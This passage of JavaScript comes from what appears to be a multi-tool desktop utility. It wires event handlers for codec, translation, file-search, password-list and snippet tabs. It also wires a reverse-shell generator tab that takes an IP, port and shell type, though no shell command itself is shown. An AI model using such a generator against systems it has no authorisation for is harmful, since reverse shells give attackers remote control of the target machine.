    if (t.id === 'qp-search') { Q.passwords.q = t.value; renderPasswordList(); return; }
    if (t.id === 'rs-ip') { Q.shell.ip = t.value; shellGenerate(); return; }
    if (t.id === 'rs-port') { Q.shell.port = t.value; shellGenerate(); return; }
    if (t.id === 'qu-search') { Q.usage.q = t.value; clearTimeout(usageTimer); usageTimer = setTimeout(loadUsage, 260); }
  }

  let usageTimer = null;

  function onGridChange(e) {
    const t = e.target;
    if (t.id === 'qc-mode') { Q.codec.mode = t.value; codecRun(); return; }
    if (t.id === 'qt-from') { Q.translate.from = t.value; return; }
    if (t.id === 'qt-to') {
      Q.translate.to = t.value;
      if (B && B.saveTranslateTarget) B.saveTranslateTarget(t.value);
      return;
    }
    if (t.id === 'qf-backend') {
      B.api.saveSettings({ filesearch: { backend: t.value } }).then(() => {
        toast(t.value === 'everything' ? '已切换 Everything，正在检查连接…' : '已切换本地索引，正在重建索引…', 'info');
        return t.value === 'everything' ? B.api.filesStartEverything() : B.api.filesReindex();
      }).then((st) => {
        if (st) Q.files.status = st;
        renderFileStatus();
        if (Q.files.q.trim()) runFileSearch();
      }).catch((e) => toast(e.message, 'error'));
      return;
    }
    if (t.id === 'qf-scope') {
      B.api.saveSettings({ filesearch: { scope: t.value } }).then(() => {
        toast(t.value === 'all' ? '已切换全盘搜索，正在重建索引…' : '已切换常用目录，正在重建索引…', 'info');
        return B.api.filesReindex();
      }).then(() => loadFileStatus(true)).catch((e) => toast(e.message, 'error'));
      return;
    }
    if (t.id === 'rs-type') { Q.shell.type = t.value; shellGenerate(); }
  }

  function onGridKeydown(e) {
    if (e.target.id === 'qt-input' && (e.ctrlKey || e.metaKey) && e.key === 'Enter') {
      e.preventDefault();
      translateRun();
    }
  }

  /* ---------------- public ---------------- */
  function openQuick(tab, text, mode) {
    if (tab === 'codec') {
      if (mode) Q.codec.mode = mode;
      if (text !== undefined && text !== null) Q.codec.input = String(text);
    } else if (tab === 'translate') {
      if (text !== undefined && text !== null) Q.translate.input = String(text);
    }
    Q.tab = tab || 'codec';
    if (B.setPage) B.setPage('quick');
    render(Q.tab);
    if (tab === 'translate' && text) translateRun();
  }

  window.ZHSSQuick = {
    init,
    render,
    renderUsage,
    setTab,
    open: openQuick,
    featureCount: TABS.length,
    loadSnippets,
    copySnippet,
    paletteSnippets: (q, limit) => {
      const previous = Q.snippets.cat;
      Q.snippets.cat = 'all';
      const rows = filteredSnippets(q, limit || 6);
      Q.snippets.cat = previous;
      return rows;
    },
    state: Q
  };
})();
